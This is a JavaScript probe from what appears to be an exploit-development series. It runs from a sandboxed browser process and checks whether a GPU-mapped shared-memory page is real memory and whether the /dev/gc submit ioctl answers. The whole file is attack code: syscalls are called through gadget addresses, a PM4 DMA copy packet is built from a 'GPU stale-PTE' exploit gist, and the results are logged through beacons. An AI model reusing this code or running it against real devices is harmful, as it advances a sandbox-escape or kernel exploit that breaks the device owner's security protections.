// p915 -- is the GPU-mapped shm page real memory, and does ioctl(/dev/gc, 0xC0108102) answer once a GPU mapping exists? (bench hex0x42424242, 2026-12-16)
//
// WHY: p914 (VERDICT 83, 84) showed that every gate of the mja00 GPU stale-PTE gist is ACCEPTED
// on 14.10 from WebContent: open /dev/gc, shm_open, ftruncate, mmap(0x11, MAP_PRIVATE), mlock,
// mprotect(0x13). It did not touch the mapped range. Two things remain open and this probe
// measures both:
//   (1) is the gate-3b page REAL memory? The /dev/gc mmap is dead MMIO: reads 0xFF, drops
//       writes (STATE.md:5638). A shm page mapped with bit 0x10 might behave the same way. A CPU
//       store of a sentinel and its readback decide it in one call.
//   (2) does 0xC0108102 answer once a GPU mapping exists in the process? 284a called it with a
//       valid page and no GPU mapping, and it did not answer. The gist submits a PM4 indirect
//       buffer through it: arg = {0, 1, ibd}, ibd = {0xc0023f00, cmd_ptr, 7}.
// This probe does NOT free, truncate or reclaim anything. The DMA packet it builds is the
// gist's copy packet (src = the private page, dst = a second page, len 0x4000); if the command
// answers and the GPU sees the mapping, the sentinel comes back in the destination.
//
//   r0  mmap a scratch page (path, arg, ibd, packet)          -> page
//   r1  paint "/dev/gc" on the scratch page
//   r2  readback; open("/dev/gc", O_RDWR)                     -> gcfd
//   r3  shm_open(SHM_ANON, O_RDWR)                            -> shmfd
//   r4  ftruncate(shmfd, 0x4000)
//   r5  mmap(0, 0x4000, 0x11, MAP_PRIVATE, shmfd, 0)          -> P   (the dangerous bit-0x10 call;
//                                                                   beacon flushed first, 1479e)
//   r6  mlock(P, 0x4000)
//   r7  SENTINEL: store_rax 0x4141414141414141 -> P+0x1000 (the gist's PAT); then getpid
//   r8  read P+0x1000 back with read_memory. 0x4141... -> real page. 0xFF.. or 0 -> not.
//       Only if REAL: mmap a second anonymous RW page D (0x4000) for the DMA destination.
//   r9  paint the PM4 packet and the indirect-buffer descriptor on the scratch page. The packet
//       is the gist's, dword by dword. HEADER CAVEAT: the gist says "pm4_type3_header(opcode
//       0x50, count 6) combined with dma_data_header() = 0x8c00c000" and does not print the
//       result; this probe uses the OR of the two, 0xDEC05005, and the count field's place is
//       an inference. Whether the ioctl answers at all does not depend on it: 284a showed the
//       command silent with any argument. If it answers here, the header is the first thing
//       to vary.
//         packet @page+0x80: 8 dwords  {hdr, ctrl=0, src(2), dst(2), len_dwords=0x1000, 0}
//         ibd    @page+0xc0:  {0xc0023f00, packet_va, 7}
//         arg    @page+0x40:  {0, 1, ibd_va}
//   r10 ioctl(gcfd, 0xC0108102, page+0x40); __error()      (beacon flushed first)
//   r11 read D back: the sentinel at D+0x1000 means the GPU copied the page
//   r12 summary
//
// READING:
//   P real, ioctl 0, sentinel in D       GC_SUBMIT_WORKS: the command answers and the GPU sees the page
//   P real, ioctl 0, D untouched          GC_SUBMIT_NO_COPY: accepted, nothing copied
//   P real, ioctl -1                     GC_SUBMIT_REFUSED: the command does not answer even with the mapping
//   P not real                           SHM_GPU_PAGE_NOT_MEMORY: the gist's victim page is not RAM here
// errno is read only after a -1. Re-assignable globals.
function gs_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 13;

  if (!globalThis.GS) {
    globalThis.GS = {
      MMAP: 477, OPEN: 5, MLOCK: 203, FTRUNCATE: 480, SHM_OPEN: 482, IOCTL: 54,
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, MAP_SHARED: 1, MAP_PRIVATE: 2, MAP_ANON: 0x1000,
      O_RDWR: 2, GC_SUBMIT: 0xc0108102,
      page: 0, P: 'na', D: 'na', done: false,
      gcfd: 'na', e_gc: 'na', shmfd: 'na', e_shm: 'na', ftr: 'na', e_ftr: 'na',
      e_P: 'na', lock: 'na', e_lock: 'na', sent: 'na', io: 'na', e_io: 'na', dst: 'na',
    };
    const K = globalThis.GS;
    K.PATH = '/dev/gc';
    K.PAT = 0x4141414141414141n;
    K.PAT_D = 0x4242424242424242n;        // the destination's pre-fill, so "untouched" is a value
  }
  const K = globalThis.GS;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_GS');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const readQ = (addr) => {
    try {
      const b = read_memory(Number(addr), 8, 'GS_Q');
      let q = 0n;
      for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
      return q;
    } catch (e) { return null; }
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const hx = v => (v === 'na' || v === undefined || v === null) ? 'na' : '0x' + (v >>> 0).toString(16);
  const paintPath = () => {
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    const out = [];
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('GS_SUM', 'gcfd=' + K.gcfd + '|errno_open=' + code(K.gcfd, K.e_gc) +
      '|shmfd=' + K.shmfd + '|ftruncate=' + K.ftr + '|P=' + hx(K.P) + '|errno_P=' + code(K.P, K.e_P) +
      '|mlock=' + K.lock + '|sentinel_P=' + (K.sent === null ? 'read_failed' : '0x' + K.sent.toString(16)) +
      '|D=' + hx(K.D) + '|ioctl=' + K.io + '|errno_ioctl=' + code(K.io, K.e_io) +
      '|D_at_1000=' + (K.dst === null ? 'read_failed' : '0x' + K.dst.toString(16)) +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    beacon('GS_SETUP', 'page=' + hx(K.page) + '|done=1');
    flush_beacons();
    if (!(Number.isSafeInteger(K.page) && K.page > 0x10000)) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      plan = paintPath().concat([getpid()[0]]);
      beacon('GS_CALL', 'op=paint_path|len=' + K.PATH.length);
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      const q = readQ(K.page);
      K.pathOk = (q === 0x0063672f7665642fn);
      beacon('GS_WRITE', 'readback=' + (K.pathOk ? 'ok' : 'mismatch') + '|done=1');
      flush_beacons();
      if (!K.pathOk) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GS_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]); K.e_gc = errnoAt(P[2]);
      beacon('GS_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GS_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR'); flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]); K.e_shm = errnoAt(P[2]);
      beacon('GS_R2', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GS_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000'); flush_beacons();
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]); K.e_ftr = errnoAt(P[2]);
      beacon('GS_R3', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        beacon('GS_CALL', 'op=mmap_priv|fd=' + K.shmfd + '|prot=0x11|MAP_PRIVATE|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.P = s64(P[1]); K.e_P = errnoAt(P[2]);
      beacon('GS_R4', 'P=' + hx(K.P) + '|errno=' + code(K.P, K.e_P) + '|done=1');
      flush_beacons();
      if (K.P === -1) { finish('SHM_GPU_BIT_REFUSED'); plan = getpid(); }
      else { plan = [sc(K.MLOCK, [K.P, 0x4000]), call(T.errno_fn, [])]; }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.lock = s64(P[1]); K.e_lock = errnoAt(P[2]);
      beacon('GS_R5', 'mlock=' + K.lock + '|errno=' + code(K.lock, K.e_lock) + '|done=1');
      flush_beacons();
      if (K.lock === -1) { finish('MLOCK_REFUSED'); plan = getpid(); }
      else {
        // THE QUESTION (1): a CPU write to the bit-0x10 page. Beacon first.
        beacon('GS_CALL', 'op=sentinel|addr=' + hx(K.P + 0x1000) + '|val=0x4141414141414141|warn=first_touch_of_gpu_page');
        flush_beacons();
        plan = [store(K.PAT, K.P + 0x1000), getpid()[0]];
      }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      K.sent = readQ(K.P + 0x1000);
      const real = (K.sent === K.PAT);
      beacon('GS_R6', 'sentinel_P=' + (K.sent === null ? 'read_failed' : '0x' + K.sent.toString(16)) + '|real=' + (real ? 1 : 0) + '|done=1');
      flush_beacons();
      if (!real) { finish('SHM_GPU_PAGE_NOT_MEMORY'); plan = getpid(); }
      else {
        beacon('GS_CALL', 'op=mmap_dest|prot=3|MAP_ANON|len=0x4000'); flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 9) {
    if (K.done) { plan = getpid(); }
    else {
      K.D = s64(P[1]);
      beacon('GS_R7', 'D=' + hx(K.D) + '|errno=' + code(K.D, errnoAt(P[2])) + '|done=1');
      flush_beacons();
      if (K.D === -1) { finish('dest_mmap_refused'); plan = getpid(); }
      else {
        // pre-fill D's watched qword so "untouched" is a value, not zero; then the packet.
        // PM4 type-3, dword by dword, as the gist gives it and as 528w encoded it:
        //   header dword = pm4_type3_header(opcode 0x50, count 6) | dma_data_header() = 0xC0005005 | 0x8C00C000
        //              = 0xDEC05005   (type 11 in [31:30], count-1 = 6 -> [29:16] hold the dma fields, opcode 0x50 in [15:8])
        //   DMA_DATA payload (opcode 0x50): [1] ctrl, [2..3] src addr, [4..5] dst addr, [6..7] length in dwords
        //   count 6 => 7 dwords of payload after the header: 8 dwords total, 32 bytes.
        const pkt = K.page + 0x80, ibd = K.page + 0xc0, arg = K.page + 0x40;
        const HDR = 0xdec05005n;
        const lo32 = v => BigInt.asUintN(32, v), hi32 = v => BigInt.asUintN(32, v >> 32n);
        const dw = [];                       // the 8 packet dwords
        dw.push(HDR);
        dw.push(0n);                                        // [1] ctrl: 0 = raw copy, no Semaphore/Fence
        const src = BigInt(K.P), dst = BigInt(K.D);
        dw.push(lo32(src), hi32(src));                      // [2],[3] src
        dw.push(lo32(dst), hi32(dst));                      // [4],[5] dst
        dw.push(0x1000n);                                   // [6] length in DWORDS: 0x4000 bytes / 4
        dw.push(0n);                                        // [7] pad
        K.dw = dw;
        const q = (i) => (dw[i + 1] << 32n) | dw[i];        // two dwords per store, low dword first
        plan = [
          store(K.PAT_D, K.D + 0x1000),
          store(q(0), pkt),          // [0] hdr  | [1] ctrl
          store(q(2), pkt + 8),      // [2] src lo | [3] src hi
          store(q(4), pkt + 0x10),   // [4] dst lo | [5] dst hi
          store(q(6), pkt + 0x18),   // [6] len  | [7] pad
          // indirect buffer descriptor: {0xc0023f00, packet_va, 7}   (7 = the IB size in dwords, the gist's value)
          store(0xc0023f00n, ibd),
          store(BigInt(pkt), ibd + 8),
          store(7n, ibd + 0x10),
          // the ioctl argument: {0, 1, ibd_va}
          store(q(0) & 0xffffffffn, arg),     // dword [0] = 0 ; [1] = 1 -> qword = 0x0000000100000000
          store(BigInt(ibd), arg + 8),
          getpid()[0],
        ];
        // fix arg[0]: the two dwords {0, 1} as one qword
        plan[10] = store(0x0000000100000000n, arg);
        K.pktAddr = pkt; K.ibdAddr = ibd; K.argAddr = arg;
        beacon('GS_CALL', 'op=paint_packet|pkt=' + hx(pkt) + '|ibd=' + hx(ibd) + '|arg=' + hx(arg) + '|src=' + hx(K.P) + '|dst=' + hx(K.D));
        flush_beacons();
      }
    }
  } else if (r === 10) {
    if (K.done) { plan = getpid(); }
    else {
      // read the packet back dword by dword against what was painted, before submitting anything
      const pkt = K.pktAddr, ibd = K.ibdAddr, arg = K.argAddr;
      let ok = true; let bad = '';
      for (let i = 0; i < 8; i += 2) {
        const got = readQ(pkt + i * 4);
        const want = (K.dw[i + 1] << 32n) | K.dw[i];
        if (got !== want) { ok = false; bad += 'pkt' + i + '=0x' + (got === null ? '?' : got.toString(16)) + ' '; }
      }
      const a0 = readQ(arg), a1 = readQ(arg + 8), i0 = readQ(ibd), i1 = readQ(ibd + 8), i2 = readQ(ibd + 0x10);
      if (a0 !== 0x0000000100000000n || a1 !== BigInt(ibd)) { ok = false; bad += 'arg '; }
      if (i0 !== 0xc0023f00n || i1 !== BigInt(pkt) || i2 !== 7n) { ok = false; bad += 'ibd '; }
      K.pktOk = ok;
      const h = readQ(pkt);
      beacon('GS_WRITE', 'which=packet|readback=' + (K.pktOk ? 'ok' : 'mismatch') + '|hdr=0x' + (h === null ? '?' : h.toString(16)) + (bad ? '|bad=' + bad.trim() : '') + '|done=1');
      flush_beacons();
      if (!K.pktOk) { finish('PACKET_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GS_CALL', 'op=ioctl_submit|fd=' + K.gcfd + '|cmd=0xc0108102|arg=' + hx(K.page + 0x40) + '|warn=never_answered_before');
        flush_beacons();
        plan = [sc(K.IOCTL, [K.gcfd, K.GC_SUBMIT, K.page + 0x40]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 11) {
    if (K.done) { plan = getpid(); }
    else {
      K.io = s64(P[1]); K.e_io = errnoAt(P[2]);
      beacon('GS_R8', 'ioctl=' + K.io + '|errno=' + code(K.io, K.e_io) + '|done=1');
      flush_beacons();
      plan = getpid();
    }
  } else if (r === 12) {
    if (K.done) { plan = getpid(); }
    else {
      K.dst = readQ(K.D + 0x1000);
      let verdict;
      if (K.io === -1) verdict = 'GC_SUBMIT_REFUSED';
      else if (K.dst === K.PAT) verdict = 'GC_SUBMIT_WORKS';
      else verdict = 'GC_SUBMIT_NO_COPY';
      finish(verdict, 'D_prefill=0x' + K.PAT_D.toString(16));
      plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function gs_done() {
  return (globalThis.POC_ROUND || 0) >= 12 || (globalThis.GS && globalThis.GS.done === true);
}

var poc_run = gs_run;
var poc_done = gs_done;
